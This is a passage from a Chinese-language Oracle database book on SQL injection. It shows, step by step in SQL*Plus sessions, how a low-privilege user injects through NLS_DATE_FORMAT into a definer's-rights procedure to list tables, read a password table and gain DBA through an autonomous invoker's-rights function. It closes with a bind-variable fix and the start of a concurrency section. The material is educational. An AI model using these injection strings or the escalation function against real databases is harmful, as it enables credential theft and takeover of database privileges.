

之前的 USER_PW 表看起来是个相当重要的表，但请记住，用户并不知道它的存在。然而，他们（拥有最小权限的用户）确实可以访问 INJ 例程：

```
EODA@ORA12CR1> create user devacct identified by foobar;
User created.
```

```
EODA@ORA12CR1> grant create session to devacct;
Grant succeeded.
```

```
EODA@ORA12CR1> grant execute on inj to devacct;
Grant succeeded.
```

因此，恶意开发者/用户可以简单地执行：

```
EODA@ORA12CR1> connect devacct/foobar;
Connected.
```

```
DEVACCT@ORA12CR1> alter session set
2 nls_date_format = '''''union select tname from tab--''';
Session altered.
```

```
DEVACCT@ORA12CR1> exec eoda.inj( sysdate )
 select username
 from all_users
 where created =
 ''union select tname from tab--'
USER_PW......
```

PL/SQL 过程已成功完成。

在之前的代码中，select 语句执行此语句（该语句不返回任何行）：

```
select username from all_users where created = ''
```

并且使用：

```
select tname from tab
```

请看最后的 -- 部分。在 SQL*Plus 中，双破折号是注释；因此这会注释掉最后的引号，而这对于使语句在语法上正确是必需的。

现在，这个 NLS_DATE_FORMAT 很有趣——大多数人甚至不知道可以在 NLS_DATE_FORMAT 中包含字符串字面量。（哎呀，许多人甚至不知道即使不使用这个“技巧”也可以这样更改日期格式。他们还不知道，即使没有 ALTER SESSION 权限，也可以更改会话（以设置 NLS_DATE_FORMAT）。）

恶意用户在这里所做的，是诱骗你的代码使用你的权限集去查询一个你本不打算让他查询的表。

ALL 字典视图将其视图限制为当前架构可以看到的表集。

当用户运行该过程时，用于授权的当前架构是该过程的所有者（简而言之，是你，而不是他们）。

他们现在可以看到该架构中有哪些表。他们看到 USER_PW 表，说：“嗯，听起来很有趣”。因此，他们尝试访问该表：

```
DEVACCT@ORA12CR1> select * from eoda.user_pw;
select * from eoda.user_pw
*
ERROR at line 1:
ORA-00942: table or view does not exist
```

恶意用户无法直接访问该表；他缺少该表的 SELECT 权限。不过，别担心，还有另一种方法。用户想了解表中的列。以下是了解表结构的一种方法：

```
DEVACCT@ORA12CR1> alter session set
  2  nls_date_format = ""'union select tname||'/'||cname from col--";
Session altered.

DEVACCT@ORA12CR1> exec eoda.inj( sysdate )

    select username
    from all_users
    where created =
    ''union select tname||'/'||cname from col--'
USER_PW/PW...
USER_PW/UNAME...
......
```

PL/SQL 过程已成功完成。

这就行了，我们知道了列名。既然知道了该架构中的表名和列名，我们可以再次更改 NLS_DATE_FORMAT 来查询该表——而不是字典表。因此，恶意用户接下来可以执行以下操作：

```
DEVACCT@ORA12CR1> alter session set
  2  nls_date_format = ""'union select uname||'/'||pw from user_pw--";
Session altered.

DEVACCT@ORA12CR1> exec eoda.inj( sysdate )

    select username
    from all_users
    where created =
    ''union select uname||'/'||pw from user_pw--'
TKYTE/TOP SECRET......
```

PL/SQL 过程已成功完成。

就这样——那个恶意开发者/用户现在掌握了你的敏感用户名和密码信息。再进一步，如果该开发者拥有 CREATE PROCEDURE 权限会怎样？可以肯定的是他会拥有（毕竟他是开发者）。他能利用这个示例走得更远吗？当然可以。那个看似无害的存储过程至少保证了对 EODA 架构具有读取权限的所有内容的读取访问权；而且，如果利用此漏洞的账户拥有 CREATE PROCEDURE，该存储过程将允许他执行 EODA 可以执行的任何命令！为了验证这一点，我们将向该架构授予 CREATE PROCEDURE，具体如下：

```
DEVACCT@ORA12CR1> connect eoda/foo
Connected.
EODA@ORA12CR1> grant create procedure to devacct;
Grant succeeded.
EODA@ORA12CR1> connect devacct/foobar;
Connected.
```

> 注意 此示例假设用户 EODA 已经带有 ADMIN OPTION 被授予了 DBA 角色。

然后以开发者身份，我们将创建一个授予 DBA 的函数。关于这个函数有两个重要事实：它是调用者权限例程，意味着它将以执行该例程的人被授予的权限来执行；并且它是 pragma autonomous_transaction 例程，意味着它创建一个子事务，在例程返回之前提交或回滚，因此使其可以从 SQL 中调用。以下是该函数：

```
DEVACCT@ORA12CR1> create or replace function foo
  2 return varchar2
  3 authid CURRENT_USER
  4 as
  5 pragma autonomous_transaction;
  6 begin
  7 execute immediate 'grant dba to devacct';
  8 return null;
  9 end;
  10 /
```

函数已创建。

现在我们所要做的就是“诱骗”EODA（一个可以将 DBA 授予他人的 DBA）运行这个函数。鉴于我们利用 SQL 注入缺陷所做的一切，这很容易。我们将设置 NLS_DATE_FORMAT 以包含对该函数的引用，并将其执行权限授予 EODA：

```
DEVACCT@ORA12CR1> alter session set
  2 nls_date_format = '''''union select devacct.foo from dual--'';
Session altered.
```

```
DEVACCT@ORA12CR1> grant execute on foo to eoda;
Grant succeeded.
```

大功告成！我们拥有了 DBA：

```
DEVACCT@ORA12CR1> select * from session_roles;
no rows selected
```

```
DEVACCT@ORA12CR1> exec eoda.inj( sysdate )

select username
from all_users
where created =
' union select devacct.foo from dual--'
.....
PL/SQL 过程已成功完成。
```

```
DEVACCT@ORA12CR1> connect devacct/foobar
Connected.
```

```
DEVACCT@ORA12CR1> select * from session_roles;

ROLE
--------------------------------------------
DBA
SELECT_CATALOG_ROLE
...
XS_RESOURCE
OLAP_DBA

24 rows selected.
```

> 提示 查询 ROLE_ROLE_PRIVS 以查看哪些角色被授予了其他角色。

那么，你本可以如何保护自己？通过使用绑定变量。例如：

```
EODA@ORA12CR1> create or replace procedure NOT_inj( p_date in date )
  2  as
  3      l_username   all_users.username%type;
  4      c            sys_refcursor;
  5      l_query      varchar2(4000);
  6  begin
  7      l_query := '
  8      select username
  9      from all_users
 10      where created = :x'
 11
 12     dbms_output.put_line( l_query );
 13     open c for l_query USING P_DATE;
 14
for i in 1 .. 5
  loop
    fetch c into l_username;
    exit when c%notfound;
    dbms_output.put_line( l_username || ' ..... ' );
  end loop;
  close c;
end;
/
```

存储过程已创建。

```
EODA@ORA12CR1> exec NOT_inj(sysdate)
```

```
select username
  from all_users
 where created = :x
```

PL/SQL 过程已成功完成。

这是一个简单明了的事实：如果你使用绑定变量，就不会遭受 SQL 注入。如果你 _不_ 使用绑定变量，你就必须仔细检查每一行代码，像一个邪恶天才（一个对 Oracle _无所不知_（每一件事）的人）一样思考，看看是否有办法攻击该代码。我不知道你怎么想，但如果我能确定 99.9999% 的代码不易受 SQL 注入影响，而我只需要担心剩下的 0.0001%（出于任何原因无法使用绑定变量），我晚上睡觉会比担心 100% 的代码都易受 SQL 注入影响时安稳得多。

无论如何，就我在此节开头开始描述的那个特定项目而言，重写现有代码以使用绑定变量是唯一可行的行动方案。结果代码运行速度快了几个数量级，系统支持的同时用户数量增加了多倍。而且代码更安全了——整个代码库不需要为 SQL 注入问题进行审查。然而，这种安全性在时间和精力方面付出了高昂的代价，因为我的客户不得不编写系统，然后 _再编写一遍_。问题不在于使用绑定变量很难或容易出错，只是他们最初没有使用它们，因此被迫回头重新审视几乎 _所有_ 代码并进行更改。如果开发人员从第一天起就明白在其应用程序中使用绑定变量至关重要，我的客户就不必付出这笔代价了。

## 了解并发控制

并发控制是数据库与文件系统区别开来，以及不同数据库彼此区别开来的一个领域。作为程序员，你的数据库应用程序在并发访问条件下正确运行至关重要，然而，人们反复未能测试这一点。如果每个人是依次进行的，某些技术可能效果不错，但当每个人同时进行时，这些技术未必效果同样好。如果你不清楚你所使用的数据库如何实现并发控制机制，那么你将：

- 破坏数据的完整性。
- 在用户数量较少时，应用程序运行速度比应有的速度更慢。
- 降低应用程序扩展到大量用户的能力。

